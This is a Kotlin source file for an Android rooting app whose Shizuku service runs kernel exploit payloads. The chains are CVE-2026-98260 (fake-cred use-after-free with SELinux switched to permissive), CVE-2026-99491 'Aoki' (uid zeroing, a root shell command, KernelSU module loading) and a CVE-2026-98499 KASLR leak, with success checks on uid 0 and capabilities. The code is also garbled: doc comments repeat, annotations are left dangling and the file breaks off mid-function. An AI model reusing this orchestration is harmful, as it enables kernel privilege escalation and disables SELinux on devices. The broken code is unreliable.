package top.honorhook.tools.ghostlock.shizuku

import android.content.Context
import android.os.Process
import androidx.annotation.Keep
import top.honorhook.tools.ghostlock.data.ManagerScanner
import java.io.ByteArrayOutputStream
import java.io.File
import java.io.RandomAccessFile
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicBoolean

/**
 * 临时 Root 的 Shizuku UserService（shell uid 进程）。
 *
 * 2026-11-29 用户指令「源码复制过来」：98260 与 99491(Aoki) 两条链的函数体
 * 逐字来自上游 `dada-cve-AN00` 的
 * `app/app/src/main/kotlin/com/ghostlock/app/shizuku/GhostlockUserService.kt`（HEAD b41d40c），
 * 只做三处本地化：包名、资产前缀加 `ghostlock/`（本仓资产都在 assets/ghostlock/）、
 * 去掉未移植后端的入口。其余后端（43499/89633/99233/98499/98937/99163）按用户指令不要。
 *
 * 2026-12-03 修复：98260 从上游的 `zerocred` 契约改回 `fake`。构建时现编的是
 * `app/third_party/cve-2026-98260/cve-2026-98260-uid0.c`，它只认 shell/daemon/caps/fake，
 * 不读 CVE98260_ZEROCRED_*，成功标记是 ROOT_SHELL_OK 而不是 ZEROCRED_OK；旧契约下每次
 * 运行都落 EXIT_NO_MATCH（假阴性），而 cred+8 的 uid/gid 零写其实已经打中（见
 * /data/local/tmp/ghostlock-app/cve98260 的实机日志）。资产名沿用 zerocred 不改，二进制
 * 仍是同一份 uid0.c，`fake` 是它自带模式，不需要 64560 的 su。
 *
 * 内核适配面：两条链的内核相关数据全在资产里，不在代码里 ——
 * 98260：`cve98260/cve-2026-98260-zerocred`（由 `cve-2026-98260-uid0.c` 现编，文件名
 * 沿用旧资产名，运行时走 `fake` 模式）；99491：`cve99491-aoki/cve-2026-99491-exp`
 * （载荷）、`cve99491-aoki/profile`（slide 可省略，省略时用 98499 leak 现取）、
 * `cve99491-aoki/syms.txt`（ko 符号表）；98499 leak 本体 `cve98499/cve-2026-98499-poc`。
 * 换内核 = 换这几份资产，不需要改本文件。
 */
@Keep
class GhostlockUserService(private val context: Context) : IGhostlockUserService.Stub() {
    private val running = AtomicBoolean(false)

    /* 98260 载荷超过一个 binder 事务，先由 App 侧分块写进这里，runCve98260 再整体取走。 */
    private val payloadLock = Any()
    private val pendingPayload = ByteArrayOutputStream()

    private companion object {
        /** 非零但可重试：没命中，设备完好。 */
        const val EXIT_NO_MATCH = 2

        /** 98260 载荷 argv[1]：YuKongA 的 fake cred + ksud late-load 链。 */
        const val ModeFake = "fake"

        /** fake 链等 ksud late-load 的上限；KSU 模块一进 /proc/modules 就算成功。 */
        const val CVE98260_KSU_WAIT_MS = 900_000L

        /* 98499 slide 提供者：载荷自己重试 8 次新的 uhid 设备（每次约 15s）；
         * service 侧对单次调用与整体取 slide 都设上限，避免卡死的 uhid 挂住后端。 */
        const val CVE98499_MAX_ATTEMPTS = 8
        const val CVE98499_ATTEMPT_TIMEOUT_MS = 120_000L
        const val CVE98499_TOTAL_TIMEOUT_MS = 180_000L

        val ANSI_REGEX = Regex("\u001B\\[[0-9;]*[A-Za-z]")
    }

    override fun runCve98260(
        callback: IGhostlockCallback,
        statusCallback: IGhostlockStatusCallback,
    ) {
        val payload = synchronized(payloadLock) {
            val bytes = pendingPayload.toByteArray()
            pendingPayload.reset()
            bytes
        }
        if (payload.isEmpty()) {
            callback.onLog("<s> error: empty CVE-2026-98260 payload")
            callback.onComplete(1)
            return
        }
        if (!running.compareAndSet(false, true)) {
            callback.onLog("<s> error: another GhostLock process is already running")
            callback.onComplete(1)
            return
        }
        Thread({
            val exitCode = runCatching {
                require(Process.myUid() == Process.SHELL_UID) {
                    "Shizuku UserService uid=${Process.myUid()}, expected ${Process.SHELL_UID}"
                }
                val procStatus = File("/proc/self/status").readText()
                require(Regex("(?m)^Seccomp:\\s*0$").containsMatchIn(procStatus)) {
                    "Shizuku UserService is still seccomp-filtered"
                }
                callback.onLog("<s> CVE-2026-98260 Android port: uid=${Process.myUid()} Seccomp=0")
                val workDir = File("/data/local/tmp/ghostlock-app/cve98260").apply {
                    require(isDirectory || mkdirs()) { "cannot create $absolutePath" }
                }
                val payloadFile = writePayload(workDir, "cve-2026-98260-uid0", payload)
                callback.onLog("<s> payload: ${payloadFile.absolutePath} (${payload.size}B, mode=fake)")
                runCve98260Fake(payloadFile, workDir, null, callback, statusCallback)
            }.getOrElse { error ->
                runCatching { callback.onLog("<s> error: ${error.message}") }
                1
            }
            running.set(false)
            runCatching { callback.onComplete(exitCode) }
        }, "ghostlock-cve98260-runner").start()
    }

    /** 与 runCve98260 配对：App 侧先把载荷分块写进来，runCve98260 再整体取走。 */
    override fun beginCve98260() {
        synchronized(payloadLock) { pendingPayload.reset() }
    }

    override fun appendCve98260(chunk: ByteArray) {
        synchronized(payloadLock) { pendingPayload.write(chunk) }
    }

    /** CVE-2026-98260 的 fake 链（YuKongA）：UAF 把 task->cred 换成构造好的全 caps
     * fake cred、清掉 selinux_state.enforcing，再交 ksud late-load 把 KernelSU 拉进
     * 本次开机。判据只有一条：/proc/modules 出现 `kernelsu `（模块活了才算 root）。
     *
     * 载荷里 `fake` 与 `zerocred` 的区别不是措辞：uid0.c 的默认分支只做一次 8 字节零写
     * （cred+8 = uid+gid），securebits/SELinux/KSU 全都不碰，探针打完就退；fake 分支才
     * 是完整的提权链。失败/超时下故意不 kill 载荷：它要 park 住 held zombie 维持 fake
     * 页，杀掉会让 init 收尸后把零写落进已释放内存。 */
    private fun runCve98260Fake(
        payloadFile: File,
        workDir: File,
        debugDir: String?,
        callback: IGhostlockCallback,
        statusCallback: IGhostlockStatusCallback,
    ): Int {
        if (!debugDir.isNullOrEmpty()) callback.onLog("<s> debug dir: $debugDir")
        val logFile = File(workDir, "cve-2026-98260.log")
        prepareLogFile(logFile)
        statusCallback.onStatus("root", "in_progress")
        if (isKernelSuLive()) {
            callback.onLog("<s> KernelSU is already live from this boot")
            statusCallback.onStatus("root", "completed")
            launchKernelSuManager(null, callback)
            return 0
        }
        /* 98260 会把 root 交给 App 选中的 manager；这条 AIDL 已不带选择参数，所以
         * 服务侧自己解析一次。解析不到就让载荷自发现（它总是优先 KernelSU）。 */
        val resolved = runCatching {
            ManagerScanner.resolveKsud(
                context.packageManager,
                null,
                File("/data/local/tmp/ghostlock-app/ksud"),
            )
        }.getOrNull()
        if (resolved != null) {
            callback.onLog("<s> ksud resolved: ${resolved.file.absolutePath} (manager=${resolved.packageName})")
        } else {
            callback.onLog("<s> no manager with libksud.so; payload will self-discover")
        }
        /* fake 链会翻全局 selinux enforcing；KSU 没起来就回滚，别把设备留在 permissive。 */
        val enforceBefore = readSelinuxEnforcing()
        callback.onLog("<b> CVE-2026-98260 fake cred -> ksud late-load (single boot, no reboot)")
        val process = ProcessBuilder(payloadFile.absolutePath, ModeFake)
            .directory(workDir)
            .redirectErrorStream(true)
            /* fake 链不 exec 交互 shell，但 stdin 指向 /dev/null 可避免任何分支继承
             * service 的管道后在 read 上停住。 */
            .redirectInput(ProcessBuilder.Redirect.from(File("/dev/null")))
            .redirectOutput(ProcessBuilder.Redirect.to(logFile))
            .apply {
                if (resolved != null) {
                    environment()["GHOSTLOCK_KSUD"] = resolved.file.absolutePath
                    environment()["GHOSTLOCK_KSU_PKG"] = resolved.packageName
                }
            }
            .start()
        val reader = Thread({
            tailSimpleLog(logFile, process, callback)
        }, "ghostlock-cve98260-log").apply {
            isDaemon = true
            start()
        }
        var rooted = false
        try {
            val deadline = System.currentTimeMillis() + CVE98260_KSU_WAIT_MS
            while (System.currentTimeMillis() < deadline) {
                if (isKernelSuLive()) {
                    rooted = true
                    break
                }
                /* 载荷自己退出且 KSU 没起来 = 这次已经失败，不必等满 15 分钟。 */
                if (!process.isAlive) break
                Thread.sleep(1_000)
            }
            if (!rooted && isKernelSuLive()) rooted = true
            callback.onLog(
                if (rooted) "<b> ROOT_SUCCESS backend=cve_2026_98260+kernelsu"
                else "<s> CVE-2026-98260: KernelSU did not come up; device was not rebooted " +
                    "(log: ${logFile.absolutePath})",
            )
            if (rooted) launchKernelSuManager(null, callback)
            return if (rooted) 0 else EXIT_NO_MATCH
        } catch (error: Throwable) {
            runCatching { callback.onLog("<s> error: ${error.message}") }
            return 1
        } finally {
            runCatching { reader.interrupt() }
            if (!rooted) {
                if (process.isAlive) {
                    /* 载荷还 park 着：late-load 可能仍在路上，此时回滚 enforcing 反而会把它打断。 */
                    callback.onLog(
                        "<s> CVE-2026-98260 payload still parked; leaving selinux enforcing to it",
                    )
                } else {
                    runCatching { restoreSelinuxEnforcing(enforceBefore, callback) }
                }
            }
            runCatching { statusCallback.onStatus("root", if (rooted) "completed" else "failed") }
        }
    }

    /** True once the late-loaded KernelSU module is listed by the kernel. */
    private fun isKernelSuLive(): Boolean = runCatching {
        File("/proc/modules").readLines().any { it.startsWith("kernelsu ") }
    }.getOrDefault(false)

    /**
     * Runs the stable 98499 slide provider (the payload retries 8 fresh uhid
     * devices internally, ~15 s per run): at most 8 service attempts, 120 s
     * per attempt and 180 s in total. Each attempt passes `--check-slide`, so
     * the payload reads the wacom OOB leak twice and only prints `SLIDE_OK`
     * when both reads agree. Parses `SLIDE_OK` and reports `SLIDE_FAIL reason=...`
     * in the log.
     */
    private fun acquireCve98499Slide(
        leak: File,
        workDir: File,
        callback: IGhostlockCallback,
        label: String = "CVE-2026-98499",
    ): Long? {
        val startedAt = System.nanoTime()
        var attempt = 0
        while (attempt < CVE98499_MAX_ATTEMPTS) {
            val elapsedMs = (System.nanoTime() - startedAt) / 1_000_000L
            val remainingMs = CVE98499_TOTAL_TIMEOUT_MS - elapsedMs
            if (remainingMs <= 0) break
            attempt++
            val capMs = minOf(CVE98499_ATTEMPT_TIMEOUT_MS, remainingMs)
            callback.onLog(
                "<b> $label: 98499 slide leak $attempt/$CVE98499_MAX_ATTEMPTS " +
                    "(${capMs / 1000}s cap, ${CVE98499_TOTAL_TIMEOUT_MS / 1000}s total)",
            )
            val diagnostic = File(workDir, "cve-2026-98499-slide-$attempt.log")
            prepareLogFile(diagnostic)
            val process = try {
                ProcessBuilder(leak.absolutePath, "--check-slide")
                    .directory(workDir)
                    .redirectErrorStream(true)
                    .redirectOutput(ProcessBuilder.Redirect.to(diagnostic))
                    .start()
            } catch (error: Exception) {
                callback.onLog("<s> error: $label: cannot start 98499 leak: ${error.message}")
                break
            }
            val reader = Thread({
                tailSimpleLog(diagnostic, process, callback)
            }, "ghostlock-cve98499-slide-log").apply {
                isDaemon = true
                start()
            }
            var timedOut = false
            if (!process.waitFor(capMs, TimeUnit.MILLISECONDS)) {
                timedOut = true
                process.destroyForcibly()
                callback.onLog(
                    "<s> error: $label: 98499 leak attempt $attempt timed out after ${capMs / 1000}s",
                )
            }
            runCatching { reader.join(2_000) }
            val text = logTail(diagnostic)
            val slide = parseSlide(text)
            if (slide != null) {
                callback.onLog("<s> $label: 98499 slide=0x" + java.lang.Long.toHexString(slide))
                return slide
            }
            val reason = parseSlideFailure(text) ?: if (timedOut) "timeout" else "no_slide"
            callback.onLog("<s> $label: 98499 leak attempt $attempt failed: reason=$reason")
        }
        return null
    }

    /** `SLIDE_OK slide=0x...` (new payload) or legacy `slide = 0x...`;
     * 2 MB aligned; zero means the flaky wacom bind. */

    /** `SLIDE_OK slide=0x...` (new payload) or legacy `slide = 0x...`;
     * 2 MB aligned; zero means the flaky wacom bind. */
    private fun parseSlide(text: String): Long? {
        val raw = Regex("(?m)^\\s*SLIDE_OK\\s+slide\\s*=\\s*(0x[0-9a-fA-F]+)")
            .find(text)?.groupValues?.get(1)
            ?: Regex("(?m)^\\s*slide\\s*=\\s*(0x[0-9a-fA-F]+)")
                .find(text)?.groupValues?.get(1)
            ?: return null
        val value = parseKernelAddress(raw) ?: return null
        if (value == 0L || (value and 0x1fffffL) != 0L) return null
        return value
    }

    /** Final `SLIDE_FAIL reason=no_node|text0|bind|slide_mismatch`. */

    /** Final `SLIDE_FAIL reason=no_node|text0|bind|slide_mismatch`. */
    private fun parseSlideFailure(text: String): String? =
        Regex("(?m)^\\s*SLIDE_FAIL\\s+reason\\s*=\\s*([a-zA-Z0-9_]+)")
            .findAll(text)
            .lastOrNull()
            ?.groupValues
            ?.get(1)

    private fun parseKernelAddress(text: String): Long? {
        val body = text.trim().removePrefix("0x").removePrefix("0X")
        if (body.isEmpty() || body.length > 16) return null
        if (!body.all { it.isDigit() || it.lowercaseChar() in 'a'..'f' }) return null
        return runCatching { java.lang.Long.parseUnsignedLong(body, 16) }.getOrNull()
    }

    override fun runCve99491Aoki(
        profile: ByteArray,
        syms: ByteArray,
        debugDir: String?,
        callback: IGhostlockCallback,
        statusCallback: IGhostlockStatusCallback,
    ): Int {
        val payload = synchronized(payloadLock) {
            val bytes = pendingPayload.toByteArray()
            pendingPayload.reset()
            bytes
        }
        if (payload.isEmpty()) {
            callback.onLog("<s> error: empty CVE-2026-99491 Aoki payload")
            callback.onComplete(1)
            return 1
        }
        if (profile.isEmpty()) {
            callback.onLog("<s> error: empty CVE-2026-99491 Aoki profile")
            callback.onComplete(1)
            return 1
        }
        if (syms.isEmpty()) {
            callback.onLog("<s> error: empty CVE-2026-99491 Aoki ko-syms table")
            callback.onComplete(1)
            return 1
        }
        if (!running.compareAndSet(false, true)) {
            callback.onLog("<s> error: another GhostLock process is already running")
            callback.onComplete(1)
            return 1
        }
        Thread({
            val exitCode = runCatching {
                runCve99491AokiBlocking(payload, profile, syms, debugDir, callback, statusCallback)
            }.getOrElse { error ->
                runCatching { callback.onLog("<s> error: ${error.message}") }
                1
            }
            running.set(false)
            runCatching { callback.onComplete(exitCode) }
        }, "ghostlock-cve99491-aoki-runner").start()
        return 0
    }

    /** CVE-2026-99491 Aoki route: the payload zeroes its own uid/euid/suid/
     * fsuid and execs one fixed shell command (no module, no KernelSU, no
     * reboot). The KASLR slide is taken from the verified CVE-2026-98499 wacom
     * leak because this payload's own single-node leak is unreliable on the
     * 6.6.118 boot; a profile that already carries `slide=` is used verbatim. */

    /** CVE-2026-99491 Aoki route: the payload zeroes its own uid/euid/suid/
     * fsuid and execs one fixed shell command (no module, no KernelSU, no
     * reboot). The KASLR slide is taken from the verified CVE-2026-98499 wacom
     * leak because this payload's own single-node leak is unreliable on the
     * 6.6.118 boot; a profile that already carries `slide=` is used verbatim. */
    private fun runCve99491AokiBlocking(
        payload: ByteArray,
        profile: ByteArray,
        syms: ByteArray,
        debugDir: String?,
        callback: IGhostlockCallback,
        statusCallback: IGhostlockStatusCallback,
    ): Int {
        require(Process.myUid() == Process.SHELL_UID) {
            "Shizuku UserService uid=${Process.myUid()}, expected ${Process.SHELL_UID}"
        }
        val procStatus = File("/proc/self/status").readText()
        require(Regex("(?m)^Seccomp:\\s*0$").containsMatchIn(procStatus)) {
            "Shizuku UserService is still seccomp-filtered"
        }
        val workDir = File("/data/local/tmp/ghostlock-app/cve99491-aoki").apply {
            require(isDirectory || mkdirs()) { "cannot create $absolutePath" }
        }
        hardenWorkDir(workDir)
        val payloadFile = writePayload(workDir, "cve-2026-99491-exp", payload)
        /* The payload only reads --syms; a canonical syms.txt keeps the path
         * stable no matter which kernel the app was built against. */
        val symsFile = File(workDir, "syms.txt")
        symsFile.writeBytes(syms)
        chmodOwnerOnly(symsFile)
        callback.onLog(
            "<s> CVE-2026-99491 Aoki payload=${payload.size}B " +
                "profile=${profile.size}B syms=${syms.size}B",
        )
        if (!debugDir.isNullOrEmpty()) callback.onLog("<s> debug dir: $debugDir")
        callback.onLog("<b> CVE-2026-99491 Aoki: cred-only root, one shell command (no module, no reboot)")

        var profileBytes = profile
        if (!Regex("(?m)^\\s*slide\\s*=").containsMatchIn(String(profile, Charsets.UTF_8))) {
            callback.onLog("<s> profile has no slide=; acquiring KASLR slide via CVE-2026-98499 leak")
            val leakFile = installCveAsset(
                "cve98499/cve-2026-98499-poc",
                workDir,
                "cve-2026-98499-poc",
                true,
            )
            val slide = acquireCve98499Slide(leakFile, workDir, callback, "CVE-2026-99491 Aoki")
            if (slide == null) {
                callback.onLog("<s> warning: no slide leaked; payload will try its own leak")
            } else {
                profileBytes = (
                    String(profile, Charsets.UTF_8).trimEnd() +
                        "\nslide=0x" + java.lang.Long.toHexString(slide) + "\n"
                    ).toByteArray(Charsets.UTF_8)
            }
        }
        val profileFile = File(workDir, "profile")
        profileFile.writeBytes(profileBytes)
        chmodOwnerOnly(profileFile)

        /* A cred-only run cannot restore the SELinux flag the way the KSU
         * late-load chain does, so remember it for the service-side fallback. */
        val enforceBefore = readSelinuxEnforcing()
        val shOut = File("/data/local/tmp/cve99491.sh.out")
        var rooted = false
        var proc: java.lang.Process? = null
        try {
        statusCallback.onStatus("root", "in_progress")
        val logFile = File(workDir, "cve-2026-99491-aoki.log")
        prepareLogFile(logFile)
        /* The payload writes the command's stdout here itself; delete the old
         * file first so a failed run cannot report a previous success. */
        runCatching { shOut.delete() }
        /* The exec'd root shell must expose the painted capability set: a
         * cred-only run that reaches uid 0 without CAP_SYS_MODULE cannot load
         * the module, so `grep Cap` is now part of the success evidence. */
        val command = "id; echo GLK_ROOT_CMD_OK; " +
            "grep -E '^(Uid|Gid):' /proc/self/status; " +
            "grep Cap /proc/self/status; echo CMD_DONE"
        val ksuMode = cve99491AokiKsuMode(workDir, callback)
        /* The payload parses --syms; CVE99491_SYMS in the environment was
         * never read, so the ko-syms asset was dead wiring until now. */
        val aokiProc = ProcessBuilder(payloadFile.absolutePath, "--syms", symsFile.absolutePath)
            .directory(workDir)
            .redirectErrorStream(true)
            .redirectOutput(ProcessBuilder.Redirect.to(logFile))
            .apply {
                environment()["GLK_ROOT_CMD"] = command
                /* ksu7-hardening (build/exp-root2-ksu7-hardening): default 1
                 * runs the in-process finit_module of the parent-patched ko;
                 * 0 is the caps-only smoke (KSU stage skipped). The old ksud
                 * late-load CLI stays opt-in via GLK_KSU_LATELOAD=1 only. */
                environment()["GLK_KSU_MODE"] = ksuMode
                environment()["CVE99491_PROFILE"] = profileFile.absolutePath
                environment()["CVE99491_SYMS"] = symsFile.absolutePath
            }
            .start()
        proc = aokiProc
        val reader = Thread({
            tailSimpleLog(logFile, aokiProc, callback)
        }, "ghostlock-cve99491-aoki-log").apply {
            isDaemon = true
            start()
        }
        val finished = aokiProc.waitFor(300, TimeUnit.SECONDS)
        if (!finished) {
            /* The payload may fork a root child; destroyForcibly alone only
             * reaps the direct child and leaves the tree holding the work dir. */
            killProcessTree(aokiProc)
            runCatching { reader.interrupt() }
            callback.onLog("<s> CVE-2026-99491 Aoki: timed out after 300s; killed payload process tree")
            runCatching { statusCallback.onStatus("root", "failed") }
            return EXIT_NO_MATCH
        }
        runCatching { reader.join(2_000) }
        val exit = aokiProc.exitValue()
        val shText = runCatching {
            if (shOut.isFile) shOut.readText() else ""
        }.getOrDefault("")
        val logText = runCatching { logFile.readText() }.getOrDefault("")
        if (shText.isNotBlank()) {
            callback.onLog("<b> CVE-2026-99491 Aoki root command output (/data/local/tmp/cve99491.sh.out):")
            shText.lineSequence().filter { it.isNotBlank() }.take(14).forEach {
                callback.onLog("<s>   $it")
            }
        } else {
            callback.onLog(
                "<s> warning: /data/local/tmp/cve99491.sh.out is missing " +
                    "(root command did not run, or the ksu8 payload dumped it into its log and cleaned it up)",
            )
        }
        /* ksu7 criteria are stricter than ksu6's "Uid: 0 0 0 0" alone: the
         * hardened payload prints `criteria: module_live=1 ksud=X_OK` and
         * `KSU_DONE rc=0` only after the in-process load succeeded, and the
         * exec'd shell must still carry the painted caps. The caps-only smoke
         * (mode 0) loads no module, so CapEff is the whole proof there.
         * ksu8 note: the payload deletes cve99491.sh.out after dumping its
         * content into the log ("---- …/cve99491.sh.out ----" section), and
         * prefixes its own lines with "[ksu] " (twice in the inline loader),
         * so Uid/Cap evidence is searched across shText+logText, the
         * KSU_DONE regex is unanchored, and EXP_RESULT is the payload's own
         * final verdict line. */
        val combined = shText + "\n" + logText
        val uidZero = Regex("(?m)^Uid:\\s*0\\s+0\\s+0\\s+0\\b").containsMatchIn(combined)
        val capsPainted = Regex("CapEff:\\s*0005000e0005000e\\b").containsMatchIn(combined)
        val ksuDoneRc = Regex("\\bKSU_DONE rc=(\\d+)").find(logText)
            ?.groupValues?.get(1)?.toIntOrNull()
        val ksuDone = ksuDoneRc == 0
        if (ksuDoneRc != null && ksuDoneRc != 0) {
            callback.onLog("<s> CVE-2026-99491 Aoki: payload reported KSU_DONE rc=$ksuDoneRc")
        }
        if (exit == 12) {
            callback.onLog("<s> CVE-2026-99491 Aoki: NEED_REBOOT (exit=12); reboot before retrying")
        }
        val moduleLive = Regex("criteria: module_live=1 ksud=\\S+_OK").containsMatchIn(logText)
        val expPass = Regex("(?m)^EXP_RESULT=PASS\\b").containsMatchIn(logText)
        val ksuOk = if (ksuMode == "0") capsPainted else ksuDone || moduleLive || expPass
        rooted = exit == 0 && uidZero && ksuOk
        if (capsPainted) {
            callback.onLog("<s> CVE-2026-99491 Aoki caps: CapEff=0005000e0005000e survived exec")
        }
        if (logText.contains("enforcing restore FAILED")) {
            callback.onLog(
                "<s> warning: payload reported enforcing restore FAILED; " +
                    "service-side restore runs in cleanup",
            )
        }
        statusCallback.onStatus("root", if (rooted) "completed" else "failed")
        callback.onLog(
            "<s> CVE-2026-99491 Aoki criteria: exit=$exit uid0=$uidZero mode=$ksuMode " +
                "caps=$capsPainted ksu_done=$ksuDone module_live=$moduleLive",
        )
        callback.onLog(
            if (rooted) "<s> CVE-2026-99491 Aoki: uid/euid/suid/fsuid all 0; root command done"
            else "<s> CVE-2026-99491 Aoki: root not confirmed (exit=$exit)",
        )
        if (rooted) launchKernelSuManager(null, callback)
        if (!rooted && exit == 12) return 12
        return if (rooted) 0 else if (exit != 0) exit else 1
        } catch (error: Throwable) {
            runCatching { callback.onLog("<s> error: ${error.message}") }
            runCatching { statusCallback.onStatus("root", "failed") }
            return 1
        } finally {
            try {
                proc?.let { if (it.isAlive) killProcessTree(it) }
                restoreSelinuxEnforcing(enforceBefore, callback)
                if (!rooted) cleanupAokiArtifacts(shOut, profileFile, symsFile, callback)
            } catch (cleanupError: Throwable) {
                runCatching { callback.onLog("<s> warning: Aoki cleanup failed: ${cleanupError.message}") }
            }
        }
    }

    /** GLK_KSU_MODE for the CVE-2026-99491 Aoki route: `1` (default) runs the
     * full KSU stage (parent-patched ko + in-process finit_module); `0` is the
     * caps-only smoke that stops after the credential paint. A field run can
     * select 0 without rebuilding the APK by writing "0" (or "1") into
     * /data/local/tmp/ghostlock-app/cve99491-aoki/ksu.mode before the run. */

    /** GLK_KSU_MODE for the CVE-2026-99491 Aoki route: `1` (default) runs the
     * full KSU stage (parent-patched ko + in-process finit_module); `0` is the
     * caps-only smoke that stops after the credential paint. A field run can
     * select 0 without rebuilding the APK by writing "0" (or "1") into
     * /data/local/tmp/ghostlock-app/cve99491-aoki/ksu.mode before the run. */
    private fun cve99491AokiKsuMode(workDir: File, callback: IGhostlockCallback): String {
        val raw = runCatching { File(workDir, "ksu.mode").readText().trim() }.getOrDefault("")
        val overridden = raw == "0" || raw == "1"
        callback.onLog(
            "<s> CVE-2026-99491 Aoki GLK_KSU_MODE=" + (if (overridden) raw else "1") +
                (if (overridden) " (from ksu.mode)" else " (default)"),
        )
        return if (overridden) raw else "1"
    }

    @Suppress("UNUSED_PARAMETER")

    /** Bring the KernelSU-family manager to the foreground once a chain
     * finishes: no exploit starts the manager itself, and the manager shows
     * its live status on open, so this is the closing step the user sees.
     * Uses the chain's explicit manager choice when it has one (98260's
     * picker), otherwise self-resolves via ManagerScanner. `am start -W`
     * from the shell uid starts exported launcher activities. */
    private fun launchKernelSuManager(managerPackage: String?, callback: IGhostlockCallback) {
        runCatching {
            val pm = context.packageManager
            val pkg = managerPackage
                ?: ManagerScanner.resolveKsud(pm, null, null)?.packageName
                ?: ManagerScanner.scan(pm, context.packageName).firstOrNull()?.packageName
            if (pkg.isNullOrBlank()) {
                callback.onLog("<s> KernelSU manager: none installed; skipping launch")
                return
            }
            val component = runProbe(
                listOf(
                    "cmd", "package", "resolve-activity", "--brief",
                    "-c", "android.intent.category.LAUNCHER", pkg,
                ),
            )?.lineSequence()?.lastOrNull { it.contains("/") }?.trim()
            if (component == null) {
                callback.onLog("<s> KernelSU manager: $pkg has no launcher activity; skipping launch")
                return
            }
            val out = runProbe(listOf("am", "start", "-W", "-n", component))
            val status = out?.lineSequence()?.firstOrNull { it.startsWith("Status:") } ?: "(no output)"
            callback.onLog("<s> KernelSU manager launched: $component [$status]")
        }.onFailure { error ->
            runCatching { callback.onLog("<s> warning: manager launch failed: ${error.message}") }
        }
    }

    /** Last 64 KiB of the payload log: enough for the [A]/[B]/[C] verdict. */
    private fun runProbe(command: List<String>): String? = runCatching {
        val process = ProcessBuilder(command).redirectErrorStream(true).start()
        if (!process.waitFor(15, TimeUnit.SECONDS)) {
            process.destroyForcibly()
            return@runCatching null
        }
        process.inputStream.bufferedReader().readText().trim().takeIf { it.isNotEmpty() }
    }.getOrNull()

    /** Bring the KernelSU-family manager to the foreground once a chain
     * finishes: no exploit starts the manager itself, and the manager shows
     * its live status on open, so this is the closing step the user sees.
     * Uses the chain's explicit manager choice when it has one (98260's
     * picker), otherwise self-resolves via ManagerScanner. `am start -W`
     * from the shell uid starts exported launcher activities. */

    /** Writes one packaged asset owner-only, 0755 when executable. */
    private fun installCveAsset(
        assetPath: String,
        workDir: File,
        name: String,
        executable: Boolean,
    ): File {
        val bytes = context.assets.open(assetPath).use { it.readBytes() }
        val temporary = File(workDir, "$name.tmp")
        val target = File(workDir, name)
        temporary.writeBytes(bytes)
        if (target.exists() && !target.delete()) {
            throw IllegalStateException("cannot replace ${target.absolutePath}")
        }
        require(temporary.renameTo(target)) { "cannot install ${target.absolutePath}" }
        require(target.setReadable(true, false)) { "cannot chmod ${target.absolutePath}" }
        require(target.setWritable(true, true)) { "cannot chmod ${target.absolutePath}" }
        require(target.setExecutable(executable, false)) { "cannot chmod ${target.absolutePath}" }
        return target
    }

    /**
     * @deprecated CVE-2026-99491 probe stage retired 2026-11-28: the read-only
     * probe failed on the 6.6.118 image and is not a chain dependency. The
     * AIDL declaration and transaction id 10 are kept only so the binder
     * interface keeps stable numbers; the enum entry, UI item and
     * Repository/Runner wiring are gone, so no app caller can reach this stub.
     * Only the Aoki variant (id 13) is offered. See
     * docs/deprecated-cves-2026-11-28.md.
     */
    @Deprecated("Retired: failed probe variant; only the Aoki route is kept")

    /**
     * The shared payload root is created with umask 0 (0777). Logs and injected
     * profiles carry kernel pointers, and a world-writable parent lets another
     * app swap a work dir for a symlink between mkdirs() and exec. Collapse the
     * root to owner-only and refuse a work dir that already resolves elsewhere.
     */
    private fun hardenWorkDir(workDir: File) {
        check(workDir.canonicalPath == workDir.absolutePath) {
            "unsafe work dir: ${workDir.absolutePath}"
        }
        workDir.parentFile?.let { root ->
            check(root.canonicalPath == root.absolutePath) {
                "unsafe payload root: ${root.absolutePath}"
            }
            runCatching {
                root.setReadable(true, true)
                root.setWritable(true, true)
                root.setExecutable(true, true)
            }
        }
        runCatching {
            workDir.setReadable(true, true)
            workDir.setWritable(true, true)
            workDir.setExecutable(true, true)
        }
    }

    /** Creates the payload log owner-only before the child inherits the fd.
     * The Shizuku service runs with umask 0, so a bare Redirect.to() would
     * leave kernel pointers world-readable in /data/local/tmp. */

    /** Creates the payload log owner-only before the child inherits the fd.
     * The Shizuku service runs with umask 0, so a bare Redirect.to() would
     * leave kernel pointers world-readable in /data/local/tmp. */
    private fun prepareLogFile(logFile: File) {
        runCatching { logFile.delete() }
        runCatching {
            logFile.createNewFile()
            logFile.setReadable(true, true)
            logFile.setWritable(true, true)
        }
    }

    /** Strict chmod 0600: clears the group/other bits that umask 0 leaves. */

    /** Strict chmod 0600: clears the group/other bits that umask 0 leaves. */
    private fun chmodOwnerOnly(file: File) {
        require(file.setReadable(false, false) && file.setWritable(false, false)) {
            "cannot chmod ${file.absolutePath}"
        }
        require(file.setReadable(true, true) && file.setWritable(true, true)) {
            "cannot chmod ${file.absolutePath}"
        }
    }

    /** SELinux enforcing flag read before a cred-only run, for the fallback. */

    /** SELinux enforcing flag read before a cred-only run, for the fallback. */
    private fun readSelinuxEnforcing(): String? =
        runCatching { File("/sys/fs/selinux/enforce").readText().trim() }.getOrNull()

    /** Service-side SELinux fallback: only the KSU late-load payload restores
     * `enforce` itself; the cred-only route relies on this after the run. */

    /** Service-side SELinux fallback: only the KSU late-load payload restores
     * `enforce` itself; the cred-only route relies on this after the run. */
    private fun restoreSelinuxEnforcing(original: String?, callback: IGhostlockCallback) {
        if (original != "1") return
        val current = runCatching { File("/sys/fs/selinux/enforce").readText().trim() }.getOrNull()
        if (current == "1") {
            callback.onLog("<s> selinux: enforcing already restored (1)")
            return
        }
        val wrote = runCatching { File("/sys/fs/selinux/enforce").writeText("1\n") }.isSuccess
        val after = runCatching { File("/sys/fs/selinux/enforce").readText().trim() }.getOrNull()
        callback.onLog(
            if (after == "1") "<s> selinux: enforcing restored (1)"
            else "<s> warning: selinux enforcing restore failed (wrote=$wrote now=$after)",
        )
    }

    /** Kill a payload and every process it forked; destroyForcibly alone only
     * reaps the direct child and can leave a root grandchild behind.
     *
     * Process.descendants() is a Java 9 API whose ProcessHandle return type is
     * missing from the Android compile surface, so the tree walk is reflective;
     * any reflection miss still falls back to killing the direct child. */

    /** Kill a payload and every process it forked; destroyForcibly alone only
     * reaps the direct child and can leave a root grandchild behind.
     *
     * Process.descendants() is a Java 9 API whose ProcessHandle return type is
     * missing from the Android compile surface, so the tree walk is reflective;
     * any reflection miss still falls back to killing the direct child. */
    private fun killProcessTree(process: java.lang.Process) {
        runCatching {
            val stream = java.lang.Process::class.java
                .getMethod("descendants")
                .invoke(process)
            val streamClass = Class.forName("java.util.stream.Stream")
